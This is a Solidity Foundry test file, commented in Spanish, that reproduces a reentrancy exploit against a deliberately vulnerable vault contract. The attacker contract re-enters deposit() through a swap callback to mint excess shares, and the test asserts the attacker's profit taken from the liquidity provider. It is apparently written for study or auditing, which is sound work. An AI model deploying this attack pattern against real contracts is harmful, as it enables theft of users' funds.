// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Test.sol";
import "../src/LibertiVaultVulnerable.sol";

contract TokenSimplificado {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract AtacanteLibertify is ISwapper {
    LibertiVaultVulnerable vault;
    uint256 amount;
    bool reentered; 

    constructor(LibertiVaultVulnerable _vault, TokenSimplificado weth, TokenSimplificado usdt) {
        vault = _vault;
        weth.approve(address(_vault), type(uint256).max);
        usdt.approve(address(_vault), type(uint256).max);
    }

    function attack(uint256 _amount) external {
        amount = _amount;
        vault.deposit(_amount, this);
    }

    function swap(uint256) external {
        require(msg.sender == address(vault));
        if (!reentered) {
            reentered = true;
            vault.deposit(amount, this); // Reentrada!!!
        }
    }

    function exit() external {
        vault.exit();
    }
}

contract LibertiVaultVulnerableTest is Test, ISwapper {
    TokenSimplificado weth;
    TokenSimplificado usdt;
    LibertiVaultVulnerable vault;

    address lp = makeAddr("lp"); // Representa a la adress que deposito lo que hay previo al ataque

    function setUp() public {
        weth = new TokenSimplificado();
        usdt = new TokenSimplificado();
        vault = new LibertiVaultVulnerable(IToken(address(weth)), IToken(address(usdt)));

        weth.mint(address(vault), 0.9 ether);
        usdt.mint(address(vault), 900 ether);
        deal(address(vault), lp, 90 ether, true); // 90 participaciones para el lp
        // Montos finales como resumen
        assertEq(weth.balanceOf(address(vault)), 0.9 ether);
        assertEq(usdt.balanceOf(address(vault)), 900 ether);
        assertEq(vault.totalSupply(), 90 ether);
    }

    function swap(uint256) external {}

    function test_DepositoNormal() public {
        usdt.mint(address(this), 100 ether);
        usdt.approve(address(vault), 100 ether);
        weth.mint(lp, 0.2 ether);
        vm.startPrank(lp);
        weth.approve(address(vault), 0.2 ether);
        vault.deposit(0.2 ether, this);
        vm.stopPrank();
        assertEq(vault.totalSupply(), 100 ether);
    }

    // Dos depósitos de 0,2 WETH anidados mintean de más.
    function test_Reentrancy_MinteaParticipacionesDeMas() public {
        AtacanteLibertify attacker = new AtacanteLibertify(vault, weth, usdt);
        weth.mint(address(attacker), 0.4 ether); // Para los dos depósitos
        usdt.mint(address(attacker), 200 ether); // Para pagar los dos swaps
        assertEq(_valueUsd(address(attacker)), 600 ether);

        attacker.attack(0.2 ether);

        assertGt(vault.balanceOf(address(attacker)), 20 ether);

        attacker.exit();
        vm.prank(lp);
        vault.exit();

        // El atacante gana aprox USD 8,57.
        assertApproxEqAbs(_valueUsd(address(attacker)), 608.57 ether, 0.01 ether);
        assertApproxEqAbs(_valueUsd(lp), 1791.43 ether, 0.01 ether);
    }

    function _valueUsd(address account) internal view returns (uint256) {
        return weth.balanceOf(account) * vault.WETH_PRICE() + usdt.balanceOf(account) * vault.USDT_PRICE();
    }
}
